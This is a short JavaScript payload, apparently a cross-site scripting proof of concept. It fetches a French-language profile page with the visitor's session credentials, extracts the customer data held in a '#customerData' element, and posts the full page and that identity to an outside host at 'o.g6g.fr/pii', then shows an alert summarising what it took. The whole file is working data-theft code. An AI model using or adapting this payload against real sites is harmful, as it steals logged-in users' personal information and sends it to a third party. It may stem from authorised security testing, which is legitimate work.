const q    = new URLSearchParams(location.search);
const PAGE = q.get('page') || '/fr/fr/profil/';
const OOB  = q.get('oob')  || 'https://o.g6g.fr';

(async () => {
    let page = '', status = '', identity = '';

    try {
        const r = await fetch(PAGE, { credentials: 'include', cache: 'no-store', referrerPolicy: 'no-referrer' });
        status = r.status + ' / ' + r.headers.get('content-type');
        page = await r.text();
    } catch (e) {
        status = 'fetch page failed';
        page = String(e);
    }

    const doc = new DOMParser().parseFromString(page, 'text/html');
    const el = doc.querySelector('#customerData');
    identity = el ? decodeURIComponent(el.getAttribute('data-customer-data') || '') : '';

    const payload = JSON.stringify({ from: location.href, page: PAGE, status, identity, body: page });

    // fire-and-forget : ne bloque pas si OOB est injoignable
    fetch(OOB + '/pii', { method: 'POST', mode: 'no-cors', body: payload });

    alert('Page: ' + PAGE + ' -> ' + status + '\nBody length: ' + page.length + '\nIdentity: ' + identity.slice(0, 200));
})();
